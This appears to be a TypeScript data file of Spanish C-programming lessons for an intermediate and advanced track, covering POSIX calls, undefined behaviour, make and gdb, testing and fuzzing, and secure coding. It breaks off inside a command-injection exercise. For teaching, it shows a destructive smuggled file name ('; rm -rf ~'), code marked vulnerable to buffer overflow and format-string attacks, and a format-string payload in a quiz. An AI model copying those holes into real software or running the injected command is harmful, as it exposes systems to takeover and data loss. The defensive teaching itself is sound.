import type { Lesson } from "../../types";

/** C: final de Hablar con el sistema y En producción (lecciones 19–24). Ver docs/curriculum/c.md */
const lessons: Lesson[] = [
  {
    slug: "c-posix-descriptores-y-procesos",
    title: "POSIX: descriptores y procesos",
    summary: "Cómo usar open, read y write en Linux manejando escrituras parciales, y cómo lanzar otro programa con fork, exec y waitpid.",
    skillId: "c",
    level: "intermedio",
    minutes: 8,
    module: "Hablar con el sistema",
    objective: "usar `open`, `read` y `write` manejando escrituras parciales, y lanzar otro programa con `fork`, `exec` y `waitpid`.",
    blocks: [
      {
        type: "p",
        text: "Un servicio manda registros a otro proceso por una tubería. Casi siempre llegan completos, pero bajo carga algunos mensajes aparecen cortados. El código hacía `write(fd, msg, largo)` una sola vez y no revisaba cuántos bytes se escribieron de verdad.",
      },
      {
        type: "term",
        term: "POSIX",
        definition: "un estándar que define cómo se usan los servicios del sistema operativo en Linux, macOS y otros Unix: archivos, procesos, tuberías y más. Windows tiene su propia API.",
      },
      {
        type: "term",
        term: "Llamada al sistema",
        definition: "un pedido directo de tu programa al sistema operativo, como «escribe estos bytes» o «crea un proceso». `read`, `write` y `fork` lo son.",
      },
      {
        type: "term",
        term: "Descriptor de archivo",
        definition: "un número entero chico que identifica algo abierto: un archivo, una tubería, una conexión de red o la terminal. `0`, `1` y `2` son la entrada, la salida y el error estándar.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en el número de turno de una oficina. No te dan la carpeta con tu trámite: te dan un número, y cada vez que vas a una ventanilla lo muestras. Un descriptor es ese número: el sistema guarda los detalles y tú solo dices «el 3». La analogía falla en algo: el número 3 no vale para otro programa, cada proceso tiene sus propios descriptores.",
      },
      { type: "h2", text: "read y write pueden quedarse cortos" },
      {
        type: "p",
        text: "A diferencia de `stdio`, estas llamadas no tienen buffer: cada `write` va directo al sistema. Y pueden transferir **menos** bytes de los que pediste, sobre todo con tuberías y conexiones de red. También pueden ser interrumpidas por una señal y fallar con `EINTR`. Por eso se escribe en un bucle:",
      },
      {
        type: "code",
        lang: "c",
        code: `#include <errno.h>
#include <unistd.h>
/* Escribe los n bytes aunque write haga escrituras parciales. */
int escribir_todo(int fd, const char *p, size_t n) {
    while (n > 0) {
        ssize_t w = write(fd, p, n);          /* bytes escritos, o -1 */
        if (w < 0) {
            if (errno == EINTR) continue;     /* interrumpida: reintenta */
            return -1;
        }
        p += w;
        n -= (size_t)w;
    }
    return 0;
}`,
        caption: "`ssize_t` es un `size_t` con signo, para poder devolver -1. Para abrir un archivo: `int fd = open(ruta, O_WRONLY | O_CREAT | O_TRUNC, 0644);` (0644: permisos del archivo nuevo) y al final `close(fd)`.",
      },
      {
        type: "check",
        question: "Tu código hace `ssize_t w = write(sock, buf, 1000);` y `w` vale 600. ¿Qué significa?",
        options: [
          "Que hubo un error y hay que cerrar la conexión, porque `write` no envió todo.",
          "Que se escribieron 600 bytes y faltan 400: hay que llamar otra vez con el resto.",
          "Que los 1000 bytes se escribieron, pero comprimidos, y ocupan solo 600 en el socket.",
        ],
        answer: 1,
        explanation: "Una escritura parcial no es un error: el sistema aceptó 600 bytes por ahora. Si no reintentas con los 400 restantes, el mensaje llega cortado, como en el problema del principio.",
      },
      { type: "h2", text: "Lanzar otro programa" },
      {
        type: "term",
        term: "Proceso",
        definition: "un programa en ejecución, con su propia memoria y sus propios descriptores. Cada proceso tiene un número identificador, el PID.",
      },
      {
        type: "p",
        text: "En POSIX, lanzar un programa lleva tres pasos: `fork` duplica tu proceso, el hijo llama a `exec` para convertirse en el otro programa, y el padre espera con `waitpid` para saber cómo terminó. Necesitas `_POSIX_C_SOURCE` definido, como viste en la lección del preprocesador:",
      },
      {
        type: "code",
        lang: "c",
        code: `#include <sys/wait.h>
#include <unistd.h>
/* Ejecuta "gzip -k <ruta>" y devuelve su código de salida, o -1 si falla. */
int comprimir(const char *ruta) {
    pid_t pid = fork();                          /* ahora hay dos procesos */
    if (pid < 0) return -1;
    if (pid == 0) {                              /* esto corre en el hijo */
        char *const args[] = {"gzip", "-k", (char *)ruta, NULL};
        execvp("gzip", args);                    /* solo vuelve si falló */
        _exit(127);
    }
    int estado;                                  /* esto corre en el padre */
    if (waitpid(pid, &estado, 0) < 0) return -1;
    return WIFEXITED(estado) ? WEXITSTATUS(estado) : -1;
}`,
      },
      {
        type: "diagram",
        caption: "`fork` devuelve dos veces: 0 en el hijo y el PID del hijo en el padre. Así cada uno sabe qué camino tomar.",
        layout: "flow",
        nodes: [
          { label: "fork()", sub: "duplica el proceso", highlight: true },
          { label: "Hijo: execvp", sub: "se convierte en gzip" },
          { label: "gzip termina", sub: "con un código de salida" },
          { label: "Padre: waitpid", sub: "lee ese código" },
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Si nunca llamas a `waitpid`, el hijo terminado queda como proceso «zombi» ocupando un lugar en la tabla del sistema. En un servidor que lanza miles de procesos, eso termina impidiendo crear nuevos. Espera siempre a tus hijos.",
      },
      {
        type: "p",
        text: "Sobre esta base se construye lo demás: `pipe` crea dos descriptores conectados y `dup2` los pone en lugar de la entrada o la salida estándar, que es como el shell arma `ls | grep`. Las señales, como `SIGTERM` al pedir que un servicio termine, se manejan con `sigaction`, y el manejador solo debería marcar una bandera.",
      },
      {
        type: "try",
        prompt: "En `comprimir`, ¿por qué los argumentos se pasan como un arreglo a `execvp` en lugar de armar el texto `\"gzip -k \" + ruta` y pasárselo a `system()`? Piensa en una ruta llamada `datos.csv; rm -rf ~`.",
        answer: "`system()` le pasa el texto a un shell, que interpreta `;` como separador de comandos: con esa ruta, borraría tu carpeta personal. Con `execvp` y un arreglo, la ruta llega a gzip como un único argumento, tal cual, sin que ningún shell la interprete.",
      },
      {
        type: "check",
        question: "En el hijo, `execvp` falla porque gzip no está instalado. ¿Por qué el código llama a `_exit(127)` después?",
        options: [
          "Porque `execvp` necesita que el proceso termine con un código para poder reportar el fallo al sistema.",
          "Porque, si no termina, el hijo seguiría ejecutando el código del padre como si fuera el padre.",
          "Porque el código 127 hace que el sistema libere la memoria del hijo antes de que el padre la reclame.",
        ],
        answer: 1,
        explanation: "Si `execvp` falla, vuelve, y el hijo sigue siendo una copia del padre. Sin `_exit`, ejecutaría el resto del programa por duplicado. 127 es el código convencional de «comando no encontrado».",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya conoces el lenguaje y cómo habla con el sistema. Es momento de entrar en el módulo de producción, empezando por el concepto que más sorprende a quien viene de otros lenguajes: el comportamiento indefinido.",
      },
    ],
    keyTakeaways: [
      "En POSIX todo lo abierto es un descriptor: un entero que pasas a `read`, `write` y `close`.",
      "`read` y `write` pueden ser parciales o interrumpirse con `EINTR`: usa un bucle.",
      "Para lanzar un programa: `fork`, `execvp` en el hijo y `waitpid` en el padre.",
      "Pasa los argumentos como arreglo a `exec`; no armes comandos de texto para `system()`.",
    ],
  },
  {
    slug: "c-comportamiento-indefinido",
    title: "Comportamiento indefinido y sanitizers",
    summary: "Qué es el comportamiento indefinido en C, por qué el optimizador puede borrar tus chequeos y cómo detectarlo con UBSan y análisis estático.",
    skillId: "c",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "reconocer los casos de comportamiento indefinido más comunes, explicar por qué el optimizador puede borrar tus chequeos y detectarlos con UBSan.",
    blocks: [
      {
        type: "p",
        text: "Tu código pasa todas las pruebas compilado con `-O0`. Lo compilas con `-O2` para producción y una validación de seguridad deja de funcionar: el chequeo sigue en el código fuente, pero ya no está en el binario. El compilador no tiene un bug. Lo borró porque tu código tenía comportamiento indefinido.",
      },
      {
        type: "p",
        text: "Viste el término varias veces en esta ruta. Ahora toca entenderlo bien, porque cambia cómo piensas el código: en C, «funciona en mi máquina» no prueba que el programa sea correcto.",
      },
      {
        type: "term",
        term: "Optimizador",
        definition: "la parte del compilador que reescribe tu programa para que corra más rápido, por ejemplo con `-O2`. Puede eliminar o reordenar código mientras el resultado sea el mismo para todo programa **correcto**.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en un contrato de alquiler que dice «el inquilino no tendrá mascotas». El dueño organiza todo suponiendo que se cumple: no pone rejas en el balcón ni seguro para daños de animales. Si igual traes un perro, nadie te prometió nada sobre lo que pase. El comportamiento indefinido es la parte del contrato que rompiste: el compilador supone que nunca ocurre.",
      },
      { type: "h2", text: "Cuando el compilador borra tu chequeo" },
      {
        type: "code",
        lang: "c",
        code: `#include <limits.h>
#include <stdbool.h>
#include <stdckdint.h>      /* C23: ckd_add, ckd_sub, ckd_mul */
/* MAL: si a + b desborda ya hubo UB; el compilador puede suponer que nunca
   pasa y convertir la condición en "b >= 0" */
bool suma_ok_mal(int a, int b) { return a + b >= a; }

/* BIEN: verificar antes de operar */
bool suma_segura(int a, int b, int *r) {
    if ((b > 0 && a > INT_MAX - b) || (b < 0 && a < INT_MIN - b)) return false;
    *r = a + b;
    return true;
}
/* BIEN, más claro: ckd_add devuelve true si hubo desbordamiento */
bool suma_c23(int a, int b, int *r) { return !ckd_add(r, a, b); }`,
        caption: "Sin C23, gcc y clang ofrecen lo mismo con `__builtin_add_overflow(a, b, r)`.",
      },
      {
        type: "p",
        text: "El mismo razonamiento borró chequeos reales en el núcleo de Linux: el código usaba un puntero y **después** comprobaba si era `NULL`. Como usar `NULL` es comportamiento indefinido, el compilador dedujo que el puntero no podía ser nulo y eliminó la comprobación. Comprueba siempre antes de usar.",
      },
      {
        type: "check",
        question: "Una función hace `int v = p->valor;` y en la línea siguiente `if (p == NULL) return -1;`. Con `-O2`, ¿qué puede pasar?",
        options: [
          "Nada: el chequeo protege igual, porque el `if` corta la función si `p` es `NULL`.",
          "El compilador puede borrar el chequeo: si `p` fuera `NULL`, ya hubo comportamiento indefinido.",
          "El compilador mueve el chequeo antes del acceso automáticamente para evitar que falle.",
        ],
        answer: 1,
        explanation: "El optimizador supone que tu programa no tiene comportamiento indefinido. Si `p->valor` ya se ejecutó, «sabe» que `p` no es nulo y el `if` sobra. El chequeo tiene que ir antes del primer uso.",
      },
      { type: "h2", text: "Los casos que tienes que reconocer" },
      {
        type: "list",
        items: [
          "Desbordar un entero con signo, dividir por cero o calcular `INT_MIN / -1`.",
          "Desplazar por una cantidad negativa o mayor o igual al ancho del tipo.",
          "Leer o escribir fuera de un arreglo, usar memoria liberada o desreferenciar `NULL`.",
          "Leer una variable local sin inicializar o modificar un literal de cadena.",
          "Leer un objeto a través de un puntero de otro tipo (reglas de aliasing), o que dos hilos escriban la misma variable sin sincronizar.",
        ],
      },
      {
        type: "term",
        term: "Aliasing estricto",
        definition: "la regla que permite al compilador suponer que punteros de tipos distintos no apuntan al mismo dato. Leer un `float` como `uint32_t` con un cast de puntero la rompe; hazlo con `memcpy`.",
      },
      {
        type: "term",
        term: "UndefinedBehaviorSanitizer (UBSan)",
        definition: "una opción de gcc y clang (`-fsanitize=undefined`) que agrega controles al programa y avisa, con archivo y línea, cuando ocurre un desbordamiento con signo, un desplazamiento inválido y otros casos.",
      },
      {
        type: "code",
        lang: "bash",
        code: `gcc -std=c17 -g -O1 -fsanitize=address,undefined \\
    cobros.c -o cobros && ./cobros
# cobros.c:18:14: runtime error: signed integer overflow:
#   2147483600 + 100 cannot be represented in type 'int'

gcc -std=c17 -fanalyzer -c cobros.c      # análisis estático: sin ejecutar`,
      },
      {
        type: "compare",
        caption: "Tres defensas que se complementan",
        columns: ["Qué encuentra", "Cuándo"],
        rows: [
          { label: "Advertencias (`-Wall -Wextra`)", values: ["Patrones sospechosos evidentes", "Al compilar, siempre"] },
          { label: "Análisis estático (`-fanalyzer`, clang-tidy, cppcheck)", values: ["Caminos del código que pueden fallar", "Al compilar o en CI"] },
          { label: "Sanitizers (ASan, UBSan)", values: ["Lo que de verdad ocurre al ejecutar", "En tests y desarrollo"] },
        ],
      },
      {
        type: "try",
        prompt: "Compila con `-fsanitize=undefined` un programa con `int x = INT_MAX; x = x + 1;` y `unsigned u = 1u << 32;`. ¿Cuántos avisos esperas? ¿Habría alguno si `x` fuera `unsigned`?",
        answer: "Dos: un desbordamiento de entero con signo y un desplazamiento mayor o igual al ancho del tipo (gcc además puede avisar del segundo al compilar). Si `x` fuera `unsigned`, sumar 1 a su máximo da la vuelta a 0, que está definido: no hay aviso por esa línea.",
      },
      {
        type: "check",
        question: "Tu equipo dice: «el programa lleva años en producción sin fallar, así que ese desbordamiento con signo no es un problema». ¿Qué responderías?",
        options: [
          "Que tienen razón: si no falló en años de uso real con datos de verdad, el código ya está probado y es seguro.",
          "Que el comportamiento indefinido puede cambiar con otro compilador, otra optimización u otro procesador: hay que corregirlo.",
          "Que alcanza con agregar un comentario explicándolo, para que nadie toque esa parte del código sin saberlo.",
        ],
        answer: 1,
        explanation: "Que funcione hoy depende de decisiones del compilador que no están garantizadas. Una actualización de gcc puede optimizar distinto y romperlo sin cambiar una línea. Corregirlo es barato; depurarlo después, carísimo.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya sabes qué buscar y con qué herramientas. Ahora vas a automatizar la construcción del proyecto con modos debug y release, y a usar un depurador para entender un fallo línea por línea.",
      },
    ],
    keyTakeaways: [
      "Comportamiento indefinido significa que el estándar no promete nada; «funciona en mi máquina» no prueba que sea correcto.",
      "El optimizador supone que no hay UB y puede eliminar chequeos escritos después del problema.",
      "Verifica antes de operar o usa `ckd_add` (C23) o `__builtin_add_overflow`; comprueba `NULL` antes de usar.",
      "Combina advertencias, análisis estático y sanitizers como ASan y UBSan.",
    ],
  },
  {
    slug: "c-make-y-depuracion-con-gdb",
    title: "Construir con make y depurar con gdb",
    summary: "Escribe un Makefile con modos debug y release que recompila solo lo necesario, y encuentra la línea de un fallo con gdb y un backtrace.",
    skillId: "c",
    level: "avanzado",
    minutes: 9,
    module: "En producción",
    objective: "escribir un Makefile con modos debug y release y encontrar la línea de un fallo con `gdb` y un backtrace.",
    blocks: [
      {
        type: "p",
        text: "Tu proyecto tiene 40 archivos `.c`. Cada persona del equipo compila con su propio comando largo, y cada una con opciones distintas. Cambiar una línea obliga a recompilar todo, aunque toque un solo archivo. Y cuando el programa se cae, la única pista es «Segmentation fault».",
      },
      {
        type: "term",
        term: "Makefile",
        definition: "un archivo que describe cómo construir un proyecto: qué archivos salen de cuáles y con qué comando. La herramienta `make` lo lee y ejecuta solo lo necesario.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en una receta de cocina con pasos que dependen de otros: la salsa necesita el tomate picado, la pizza necesita la salsa y la masa. Si cambias la masa, no vuelves a picar el tomate. `make` funciona así: mira qué ingrediente cambió (por la fecha del archivo) y rehace solo los pasos que dependen de él.",
      },
      { type: "h2", text: "Un Makefile con dos modos" },
      {
        type: "code",
        lang: "makefile",
        code: `MODE    ?= debug
CFLAGS  = -std=c17 -Wall -Wextra -MMD -MP
ifeq ($(MODE),release)
  CFLAGS += -O2 -DNDEBUG
else
  CFLAGS += -g -O0 -fsanitize=address,undefined
  LDFLAGS += -fsanitize=address,undefined
endif
B   = build/$(MODE)
OBJ = $(patsubst src/%.c,$(B)/%.o,$(wildcard src/*.c))
$(B)/app: $(OBJ)
\t$(CC) $(LDFLAGS) $^ -o $@
$(B)/%.o: src/%.c
\t@mkdir -p $(B) && $(CC) $(CFLAGS) -c $< -o $@
-include $(OBJ:.o=.d)`,
        caption: "Usa `make` para debug y `make MODE=release` para producción. Las recetas empiezan con un tabulador real.",
      },
      {
        type: "term",
        term: "Objetivo (target)",
        definition: "lo que una regla de `make` construye, como `build/debug/app`. Lo acompañan sus dependencias (de qué archivos sale) y la receta (el comando).",
      },
      {
        type: "list",
        items: [
          "`$@` es el objetivo, `$<` la primera dependencia y `$^` todas las dependencias.",
          "`-MMD -MP` hace que gcc anote qué headers usa cada `.c`; con el `-include` de la última línea, cambiar un header recompila lo que lo usa.",
          "Cada modo compila en su carpeta, así no se mezclan objetos con opciones distintas.",
          "`make -j8` compila 8 archivos a la vez. En proyectos grandes, CMake o Meson generan esto por ti.",
        ],
      },
      {
        type: "check",
        question: "Cambias un campo de un struct en `cliente.h`. El Makefile no tiene `-MMD -MP` ni el `-include`. Corres `make` y el programa falla de formas absurdas. ¿Por qué?",
        options: [
          "Porque `make` no sabe compilar headers y los ignora aunque los cambies, así que el cambio no entra.",
          "Porque `make` no sabía que los `.c` dependían de `cliente.h` y algunos objetos quedaron con el struct viejo.",
          "Porque los structs no pueden cambiar una vez compilados y hay que reinstalar el compilador para usarlos.",
        ],
        answer: 1,
        explanation: "Sin las dependencias de headers, `make` solo mira los `.c`. Quedan enlazados objetos que creen que el struct tiene tamaños distintos: corrupción de memoria imposible de entender. `-MMD -MP` lo resuelve; ante la duda, borra la carpeta `build`.",
      },
      { type: "h2", text: "Depurar con gdb" },
      {
        type: "term",
        term: "Breakpoint",
        definition: "un punto del programa donde le pides al depurador que se detenga, para mirar el valor de las variables antes de seguir.",
      },
      {
        type: "term",
        term: "Backtrace",
        definition: "la lista de funciones que se estaban ejecutando, una dentro de otra, en el momento en que el programa se detuvo: quién llamó a quién hasta llegar ahí.",
      },
      {
        type: "p",
        text: "Para que `gdb` muestre nombres de variables y números de línea, compila con `-g` (el modo debug de arriba ya lo hace). Después ejecutas el programa dentro del depurador y, cuando se detiene, inspeccionas:",
      },
      {
        type: "code",
        lang: "text",
        code: `$ gdb --args ./build/debug/app ventas.csv
(gdb) run                      # ejecuta hasta el fallo o un breakpoint
Program received signal SIGSEGV, Segmentation fault.
(gdb) backtrace                # ¿en qué función y línea?, ¿quién la llamó?
#0  sumar_linea (l=0x0) at src/ventas.c:42
#1  procesar (f=0x5555...) at src/ventas.c:88
(gdb) frame 1                  # pararse en el llamador
(gdb) print *f                 # ver el contenido de un struct
(gdb) break sumar_linea        # detenerse al entrar en esa función
(gdb) next / step              # siguiente línea / entrar en la llamada
(gdb) watch total              # detenerse cuando cambie total`,
        caption: "`l=0x0` dice que `sumar_linea` recibió un puntero NULL: el error está en quien la llamó.",
      },
      {
        type: "try",
        prompt: "Mirando el backtrace de arriba, ¿en qué función buscarías primero el error y qué variable revisarías?",
        answer: "En `procesar`, en `src/ventas.c:88`: es quien llamó a `sumar_linea` con `l = NULL`. Con `frame 1` te paras ahí y revisas de dónde sale el puntero que pasó; por ejemplo, una lectura que devolvió `NULL` al final del archivo y nadie comprobó.",
      },
      {
        type: "callout",
        tone: "tip",
        text: "Antes de llenar el código de `printf`, prueba en este orden: el informe del sanitizer (suele traer la línea exacta), el backtrace de gdb y, si el problema es con archivos o red, `strace ./app`, que muestra cada llamada al sistema y su resultado.",
      },
      {
        type: "check",
        question: "Un bug aparece solo en el binario de release y no puedes reproducirlo en debug. ¿Qué te conviene probar primero?",
        options: [
          "Dejar de usar `-O2` en producción, porque las optimizaciones agresivas son las que crean ese tipo de bug.",
          "Compilar release con `-g` y sanitizers: un bug que aparece solo al optimizar suele ser comportamiento indefinido.",
          "Agregar `printf` en las funciones sospechosas hasta que el bug desaparezca y dejar esos `printf` en el código.",
        ],
        answer: 1,
        explanation: "La optimización revela el comportamiento indefinido que en `-O0` pasaba desapercibido. Con `-O2 -g -fsanitize=address,undefined` reproduces las condiciones de release y además ves la causa. Agregar `printf` puede esconder el bug sin arreglarlo.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Depurar es encontrar un error que ya existe. Mejor es que no llegue a producción: en la próxima lección vas a escribir tests para tus módulos de C y a dejar que un fuzzer busque los casos que no se te ocurrieron.",
      },
    ],
    keyTakeaways: [
      "`make` reconstruye solo lo que cambió, según objetivos, dependencias y fechas.",
      "Genera las dependencias de headers con `-MMD -MP` y separa los modos debug y release.",
      "Compila con `-g` para depurar; `run`, `backtrace`, `frame`, `print`, `break` y `watch` cubren casi todo en gdb.",
      "Ante un fallo, mira primero el sanitizer y el backtrace, antes de agregar `printf`.",
    ],
  },
  {
    slug: "c-testing-y-fuzzing",
    title: "Tests y fuzzing en C",
    summary: "Cómo escribir tests unitarios para un módulo en C, correrlos con sanitizers en CI y encontrar casos borde con un fuzzer como libFuzzer.",
    skillId: "c",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "escribir tests unitarios para un módulo en C, correrlos con sanitizers en CI y encontrar casos borde con un fuzzer.",
    blocks: [
      {
        type: "p",
        text: "Arreglaste un bug en la tabla hash del sistema de inventario. Una semana después, alguien optimiza la función de redimensionado y, sin saberlo, rompe el borrado de claves. Nadie lo nota hasta que faltan productos en el catálogo. Una prueba de dos líneas lo hubiera detectado en segundos.",
      },
      {
        type: "term",
        term: "Test unitario",
        definition: "un programa chico que usa una parte de tu código, como un módulo, con datos conocidos y verifica que el resultado sea el esperado.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en la lista de control de un piloto antes de despegar: los mismos puntos, en el mismo orden, cada vuelo. No porque el piloto sea descuidado, sino porque así nada se escapa. Los tests son esa lista: corren solos cada vez que alguien cambia el código.",
      },
      { type: "h2", text: "Tests sin magia" },
      {
        type: "p",
        text: "En C no hay un framework de tests oficial. Muchos equipos usan Unity, cmocka o Criterion, pero la idea de fondo es simple, y verla sin bibliotecas ayuda a entenderlas:",
      },
      {
        type: "code",
        lang: "c",
        code: `#include <stdio.h>
#include "cola.h"

static int fallas = 0;
#define ESPERAR(cond) do { if (!(cond)) { \\
    fprintf(stderr, "%s:%d: falló %s\\n", __FILE__, __LINE__, #cond); fallas++; } } while (0)

static void test_sale_el_primero(void) {
    Cola *c = cola_crear(2);
    int x = 0;
    ESPERAR(cola_agregar(c, 1) && cola_agregar(c, 2));
    ESPERAR(cola_sacar(c, &x) && x == 1);      /* primero en entrar, primero en salir */
    cola_destruir(c);
}
int main(void) { test_sale_el_primero(); return fallas ? 1 : 0; }`,
        caption: "El código de salida distinto de 0 es lo que hace fallar el paso de CI.",
      },
      {
        type: "list",
        items: [
          "Prueba los bordes: cola vacía, cola llena, capacidad 0, claves de un byte, textos con acentos.",
          "Prueba los errores: qué devuelve cada función cuando algo falla.",
          "Compila los tests con `-fsanitize=address,undefined`: así un test que «pasa» con una fuga o un desbordamiento igual falla.",
        ],
      },
      {
        type: "check",
        question: "Un test de la cola pasa siempre, pero ASan no está activado. Más tarde, con ASan, el mismo test falla con «heap-buffer-overflow». ¿Qué significa?",
        options: [
          "Que ASan da falsos positivos y conviene desactivarlo.",
          "Que el código ya tenía un desbordamiento: sin ASan salía bien por casualidad.",
          "Que el test está mal escrito, porque un test correcto pasa con o sin ASan activado.",
        ],
        answer: 1,
        explanation: "En C, un acceso fuera de límites puede no cambiar el resultado de un test. ASan hace visible el error que ya estaba. Por eso los tests de C se corren siempre con sanitizers.",
      },
      { type: "h2", text: "Que la máquina invente los casos" },
      {
        type: "term",
        term: "Fuzzing",
        definition: "una técnica que genera millones de entradas al azar, y cada vez más raras, para tu código, buscando las que lo hacen fallar. Es muy efectiva en código C que procesa datos de afuera.",
      },
      {
        type: "p",
        text: "Los tests prueban los casos que se te ocurrieron. Un fuzzer prueba los que no: un CSV con 10.000 comas seguidas, una línea sin salto final, bytes inválidos en UTF-8. Combinado con ASan, cada falla de memoria que encuentra se guarda como un archivo que la reproduce.",
      },
      {
        type: "code",
        lang: "c",
        code: `#include <stddef.h>
#include <stdint.h>
#include "csv.h"

/* libFuzzer llama a esta función millones de veces con entradas distintas. */
int LLVMFuzzerTestOneInput(const uint8_t *datos, size_t n) {
    csv_parsear((const char *)datos, n);     /* no debe fallar con nada */
    return 0;
}

/* clang -g -fsanitize=fuzzer,address fuzz_csv.c csv.c -o fuzz_csv
   ./fuzz_csv        → si encuentra una falla, guarda la entrada en crash-...  */`,
        caption: "AFL++ es otro fuzzer muy usado; los dos aceptan esta misma función de entrada.",
      },
      {
        type: "term",
        term: "Integración continua (CI)",
        definition: "un servicio que, en cada cambio que alguien sube, compila el proyecto y corre los tests automáticamente, y avisa si algo falla antes de que llegue a producción.",
      },
      {
        type: "try",
        prompt: "Arma la lista de pasos que debería correr la CI en cada cambio de un proyecto en C, usando lo que viste en la ruta. Piensa en compilar, probar y analizar.",
        answer: "Una buena lista: compilar con `-Wall -Wextra -Werror`; compilar y correr los tests con `-fsanitize=address,undefined`; correr el análisis estático (`-fanalyzer` o clang-tidy); correr el fuzzer unos minutos sobre los parsers; y compilar el modo release para asegurarse de que también funciona. Si algo falla, el cambio no se integra.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Error típico: testear solo el «camino feliz». En C, los bugs graves viven en los bordes: el buffer exactamente lleno, el `malloc` que falla, el archivo vacío. Si un test no puede fallar con ningún bug realista, no está protegiendo nada.",
      },
      {
        type: "check",
        question: "Tu módulo lee archivos de configuración que suben los usuarios. ¿Qué agrega el fuzzing a los tests unitarios que ya tienes?",
        options: [
          "Nada: si los tests unitarios pasan, el parser ya es correcto para cualquier archivo que suba un usuario.",
          "Prueba sola entradas raras que nadie pensó y, con ASan, detecta errores de memoria explotables.",
          "Reemplaza a los tests unitarios, así que puedes borrarlos y dejar solo el fuzzer corriendo cada noche.",
        ],
        answer: 1,
        explanation: "Los tests verifican lo que esperas; el fuzzing busca lo que no esperas, justo en el código que recibe datos de afuera. Son complementarios: los tests documentan el comportamiento y el fuzzer encuentra los agujeros.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Muchos de los fallos que encuentra un fuzzer son, además, fallas de seguridad. En la próxima lección vas a ver cómo se explotan los errores clásicos de C y qué protecciones activar para que un atacante no los aproveche.",
      },
    ],
    keyTakeaways: [
      "Un test unitario es un programa que usa tu módulo con datos conocidos y devuelve un código distinto de 0 si algo falla.",
      "Prueba bordes y errores, no solo el camino feliz, y corre los tests siempre con ASan y UBSan.",
      "El fuzzing genera millones de entradas para encontrar los casos que no imaginaste, sobre todo en parsers.",
      "La CI compila con advertencias como errores, corre tests con sanitizers, análisis estático y fuzzing en cada cambio.",
    ],
  },
  {
    slug: "c-codificacion-segura",
    title: "Codificación segura y hardening",
    summary: "Cómo se explotan los desbordamientos de buffer y las format strings, cómo evitarlos en C y qué protecciones del compilador activar en producción.",
    skillId: "c",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "corregir desbordamientos de buffer y format strings, evitar la inyección de comandos y activar las protecciones del compilador.",
    blocks: [
      {
        type: "p",
        text: "Un router hogareño tiene una página de configuración escrita en C. Alguien descubre que, si escribe un nombre de red de 300 caracteres, puede ejecutar sus propias órdenes en el router. No hay contraseña de por medio: solo un `strcpy` a un buffer de 64 bytes.",
      },
      {
        type: "p",
        text: "Buena parte de las vulnerabilidades graves de las últimas décadas, en sistemas operativos, navegadores y dispositivos de red, son errores de memoria en C o C++. Tu código en C suele estar justo en la frontera con datos de afuera: paquetes de red, archivos, formularios. Ahí se juega la seguridad.",
      },
      {
        type: "term",
        term: "Exploit",
        definition: "una entrada o técnica diseñada para aprovechar un error de un programa y hacer que haga algo que no debía, como ejecutar código del atacante o filtrar datos.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en un formulario en papel con un casillero para el nombre. Si alguien escribe tan largo que pisa el casillero de «monto a pagar» con su propio número, y la oficina procesa lo que lee, el atacante eligió cuánto pagar. Un desbordamiento en la pila hace eso con la dirección a la que vuelve una función.",
      },
      { type: "h2", text: "Desbordamientos y format strings" },
      {
        type: "code",
        lang: "c",
        code: `#include <stdio.h>
#include <string.h>
void saludar_mal(const char *nombre) {
    char buf[64];
    strcpy(buf, nombre);              /* VULNERABLE: nombre de 300 bytes desborda */
    printf(buf);                      /* VULNERABLE: el usuario controla el formato */
}
int saludar(const char *nombre) {
    char buf[64];
    size_t n = strnlen(nombre, sizeof buf);
    if (n == sizeof buf) return -1;   /* muy largo: rechazar, no recortar en silencio */
    memcpy(buf, nombre, n + 1);
    printf("Hola, %s\\n", buf);        /* el formato siempre es una constante */
    return 0;
}`,
      },
      {
        type: "term",
        term: "Format string",
        definition: "la plantilla de `printf` y sus parientes. Si la escribe el usuario, puede usar `%x` o `%s` para leer memoria y `%n` para escribirla.",
      },
      {
        type: "check",
        question: "Un servicio registra lo que envían los clientes con `syslog(LOG_INFO, mensaje)`. Un cliente envía `\"%s%s%s%s\"`. ¿Qué puede pasar?",
        options: [
          "Nada: se registra el texto `%s%s%s%s` tal cual, porque `syslog` no interpreta lo que recibe.",
          "`syslog` lo toma como formato y lee memoria como si fueran textos: puede filtrar datos o caerse.",
          "El compilador ya bloqueó esa entrada, porque `-Wall` rechaza los `%` en textos que llegan de afuera.",
        ],
        answer: 1,
        explanation: "`syslog`, `printf`, `fprintf` y `snprintf` tratan su argumento de formato como plantilla. La corrección es pasar siempre un formato fijo: `syslog(LOG_INFO, \"%s\", mensaje)`. `-Wformat-security` avisa de este patrón.",
      },
      { type: "h2", text: "Otras puertas de entrada" },
      {
        type: "term",
        term: "Inyección de comandos",
        definition: "cuando un dato del usuario termina dentro de un comando que ejecuta un shell, y el usuario agrega sus propias órdenes, por ejemplo con `;`.",
      },
      {
        type: "list",
        items: [
          "**Enteros en tamaños**: `n * sizeof(T)` con `n` del atacante puede dar la vuelta y reservar un buffer diminuto. Usa `calloc` o `ckd_mul`.",
          "**Comandos**: no armes textos para `system()` o `popen()` con datos de afuera; usa `execvp` con un arreglo de argumentos.",
          "**Revisar y después usar**: comprobar un archivo con `access()` y luego abrirlo deja una ventana para cambiarlo. Abre primero y verifica sobre lo abierto.",
          "**Secretos en memoria**: borra contraseñas con `explicit_bzero` o `memset_explicit` (C23); un `memset` final puede ser eliminado por el optimizador.",
        ],
      },
      {
        type: "try",
        prompt: "Revisa esta línea de un servicio que comprime los archivos que suben los usuarios: `snprintf(cmd, sizeof cmd, \"gzip %s\", nombre_subido); system(cmd);`. ¿Qué nombre de archivo usaría un atacante y cómo la reescribirías?",
